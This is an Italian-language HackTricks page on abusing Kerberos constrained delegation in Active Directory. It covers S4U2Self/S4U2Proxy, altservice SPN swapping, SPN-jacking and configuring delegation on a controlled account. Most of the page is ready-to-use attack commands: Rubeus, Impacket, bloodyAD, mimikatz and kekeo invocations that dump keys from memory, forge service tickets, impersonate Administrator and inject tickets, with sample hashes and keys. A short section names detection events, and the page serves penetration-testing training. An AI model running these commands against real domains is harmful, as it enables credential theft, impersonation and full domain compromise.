# <span class="translation-source-anchor" id="constrained-delegation"></span>Delega vincolata

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Delega vincolata

Usando questo, un amministratore di dominio può **autorizzare** un computer a **impersonare un utente o un computer** per qualsiasi **servizio** di una macchina.

- **Servizio per l'utente verso sé stesso (_S4U2self_):** qualsiasi **account di servizio proprietario di uno SPN** può in genere ottenere un TGS a sé stesso per conto di un utente arbitrario. Se l'account dispone anche di [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) in _userAccountControl_, il TGS è **inoltrabile**; questo rende la transizione di protocollo direttamente utile per la **delegazione vincolata classica**.
- **Servizio per l'utente tramite proxy (_S4U2proxy_):** un **account di servizio** può ottenere un TGS per conto di un utente verso gli SPN elencati in **msDS-AllowedToDelegateTo**. Il ticket di prova usato in S4U2Proxy deve essere un ticket **inoltrabile** verso il servizio delegante: un ticket client-servizio reale acquisito dalla vittima oppure uno generato con **S4U2Self + T2A4D**.

**Nota**: se in AD un utente è contrassegnato come «_Account sensibile e non delegabile_» oppure è membro di **Protected Users**, in genere **non sarà possibile impersonarlo** tramite la delegazione vincolata. Nei domini moderni, quando si prendono di mira account abilitati alla delegazione, preferire materiale **AES** alle ipotesi basate solo su RC4.

Ciò significa che, se **compromettete l'hash del servizio** , potete **impersonare utenti** e ottenere **accesso** per loro conto a qualsiasi **servizio** sulle macchine indicate (possibile **escalation dei privilegi**).

Inoltre, **non avrete accesso soltanto al servizio che l'utente può impersonare, ma anche a qualsiasi servizio** , perché lo SPN (il nome del servizio richiesto) non viene verificato (nel ticket questa parte non è crittografata né firmata). Pertanto, se avete accesso al **servizio CIFS** , potete accedere anche al **servizio HOST** usando, ad esempio, il flag `/altservice` di Rubeus. La stessa vulnerabilità dovuta alla sostituzione dello SPN viene sfruttata da **Impacket getST -altservice** e da altri strumenti.

Inoltre, l'**accesso al servizio LDAP sul DC** è ciò che serve per sfruttare un **DCSync**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Nota per gli operatori:** non fidatevi delle sole schermate di **ADUC** o BloodHound per verificare **gMSA/sMSA** . Questi account spesso non mostrano la consueta scheda Delegation; enumerate direttamente gli attributi grezzi **`userAccountControl`** e **`msDS-AllowedToDelegateTo`** .

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Delegazione vincolata con transizione di protocollo e solo Kerberos

Se l'account compromesso ha **T2A4D**, in genere potete completare l'intera catena **`S4U2Self -> S4U2Proxy`** disponendo soltanto della chiave/del TGT del servizio.<sup>[[2]](#references)</sup>

Se dispone solo di **`msDS-AllowedToDelegateTo`** (la modalità classica **«Usa solo Kerberos»** ), la delegazione può comunque essere sfruttabile, ma il ticket di prova per S4U2Proxy deve essere un **ticket utente-servizio inoltrabile** diretto al servizio delegante. Una possibilità è acquisire un TGS della vittima da **LSASS/ccache** e passarlo alla seconda fase (`/tgs:` in Rubeus). Un ticket S4U2Self **non inoltrabile** **non** è sufficiente per la delegazione vincolata classica; se è l'unico ticket di prova disponibile, verificate invece la [delegazione vincolata basata sulle risorse](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Un'altra possibilità, subordinata a determinate condizioni, è effettuare un primo passaggio RBCD [RBCD](resource-based-constrained-delegation.md) verso il servizio delegante: se genera un ticket **inoltrabile** per l'utente e il servizio previsti, quel ticket può essere verificato come prova per un successivo passaggio S4U2Proxy in modalità solo Kerberos. Verificate i flag del primo ticket, lo SPN del servizio delegante, la relativa lista di destinazioni consentite e le eventuali restrizioni alla delega dell'utente; il solo controllo di un attributo RBCD non dimostra che il secondo passaggio sia possibile.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Note sulla delegazione vincolata tra domini (dal 2025 in poi)

Da **Windows Server 2012/2012 R2** , il KDC supporta la **delega vincolata tra domini/foreste** tramite le estensioni S4U2Proxy. Le versioni moderne (Windows Server 2016–2025) mantengono questo comportamento e aggiungono due SID PAC per indicare la transizione di protocollo:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) quando l’utente ha eseguito l’autenticazione normalmente.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) quando un servizio ha attestato l’identità tramite la transizione di protocollo.

Se viene usata la transizione di protocollo tra domini, nel PAC è previsto `SERVICE_ASSERTED_IDENTITY`, a conferma che il passaggio S4U2Proxy è riuscito.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Strumenti Impacket / Linux (altservice e S4U completo)

Le versioni recenti di Impacket (0.11.x+) espongono la stessa catena S4U e lo scambio di SPN di Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Se preferisci creare prima lo ST dell’utente (ad esempio, disponendo solo di un hash offline), abbina **ticketer.py** a **getST.py** per S4U2Proxy. Anche `tgssub.py` è utile quando hai già una ccache funzionante e devi solo sostituire la classe del servizio per lo stesso host. Consulta il problema aperto di Impacket #1713 per conoscere i problemi attuali (KRB_AP_ERR_MODIFIED quando lo ST contraffatto non corrisponde alla chiave SPN).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-jacking: reindirizzare una destinazione di delega vincolata

La delega vincolata classica autorizza una **stringa SPN** in `msDS-AllowedToDelegateTo`, non un SID di destinazione immutabile. Durante S4U2Proxy, il KDC risolve l’account che possiede attualmente tale SPN e cifra il ticket del servizio con la chiave a lungo termine di quell’account. Pertanto, il controllo dell’account delegante insieme a `WriteSPN` su un altro account di servizio/computer può reindirizzare un vincolo di delega invariato senza `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Esistono due varianti:<sup>[[5]](#references)</sup>

- **SPN-jacking fantasma:** lo SPN consentito è orfano perché il suo precedente proprietario è stato eliminato, rinominato o privato dello SPN. Aggiungilo direttamente all’account di destinazione desiderato.
- **SPN-jacking attivo:** lo SPN appartiene ancora a un account sorgente. La convalida degli SPN duplicati normalmente impedisce la scrittura sulla destinazione, quindi occorre `WriteSPN` su entrambi gli oggetti: rimuovilo dalla sorgente, aggiungilo alla destinazione, ottieni il ticket e ripristina la registrazione originale.

Il seguente flusso Linux astratto sposta uno SPN consentito, esegue S4U come principale delegante compromesso e riscrive il nome del servizio nel ticket in modo da usare un servizio utile sulla nuova destinazione.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` è il secondo primitivo, distinto. Il ticket S4U2Proxy è stato cifrato per l’account che ora possiede `$DELEGATED_SPN`; poiché il nome del servizio nel ticket (`sname`) si trova al di fuori del corpo cifrato del ticket, gli strumenti possono sostituire un’altra classe di servizio/hostname il cui servizio usa la stessa chiave dell’account. Lo SPN-jacking modifica innanzitutto **la chiave dell’account** che protegge il ticket, mentre la sostituzione della classe del servizio modifica **dove viene presentato quel ticket**.<sup>[[5]](#references)[[6]](#references)</sup>

Per lo SPN-jacking attivo, inverti le due scritture LDAP subito dopo aver ottenuto il ticket, così da non interrompere il servizio legittimo. Sui DC con controllo degli account computer abilitato, cerca l’evento di sicurezza **4742** in cui `servicePrincipalName` viene rimosso da un computer e aggiunto poco dopo a un altro, soprattutto quando il nome host dello SPN differisce da `dNSHostName` della destinazione. Correla con l’evento **4769**: S4U2Self presenta lo stesso account come client/servizio, mentre S4U2Proxy valorizza **Servizi transitati**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Configurare la delega su un account controllato

Questo percorso richiede **accesso effettivo in scrittura** agli attributi di delega dell’account computer o servizio (ad esempio, `GenericAll` oppure `WriteDACL` seguito da una modifica dell’ACL) **e** il diritto utente `SeEnableDelegationPrivilege` per l’account che effettua la modifica LDAP. Microsoft richiede tale privilegio quando viene modificato `msDS-AllowedToDelegateTo`; i soli diritti di controllo sull'oggetto non sono sufficienti per aggirare questo requisito. Verifica entrambi i prerequisiti prima di usare un client LDAP come **bloodyAD** per impostare la delega con transizione del protocollo delega.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Un account computer esistente può essere un candidato anche quando `ms-DS-MachineAccountQuota` è pari a zero: tale quota limita la procedura predefinita per creare nuovi computer, non i diritti su un oggetto esistente. Per usare la delega configurata, devi inoltre avere il controllo della chiave o della password dell'account delegante, un nome principale del servizio valido e un utente di destinazione le cui credenziali siano delegabili. Queste condizioni e i diritti effettivi di accesso alla directory vanno verificati separatamente.

- Passaggio 1: **ottenere il TGT del servizio consentito**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Esistono **altri modi per ottenere un ticket TGT** oppure la chiave **RC4** o **AES256** senza essere SYSTEM sul computer, come il Printer Bug e la delega non vincolata, il relay NTLM e l'abuso di Active Directory Certificate Services
>
> **È sufficiente avere quel ticket TGT (o l'hash) per eseguire questo attacco senza compromettere l'intero computer.**

- Passaggio 2: **ottenere un TGS per il servizio impersonando l'utente**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Ulteriori informazioni su ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) e [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Panoramica della delega Kerberos vincolata (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Abuso della delega con Impacket (Parte 2): delega vincolata (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Delega Kerberos vincolata (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity Killed the Domain: una panoramica offensiva di Kerberos (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: un caso limite nell'abuso di WriteSPN](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - Pirata HTB](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
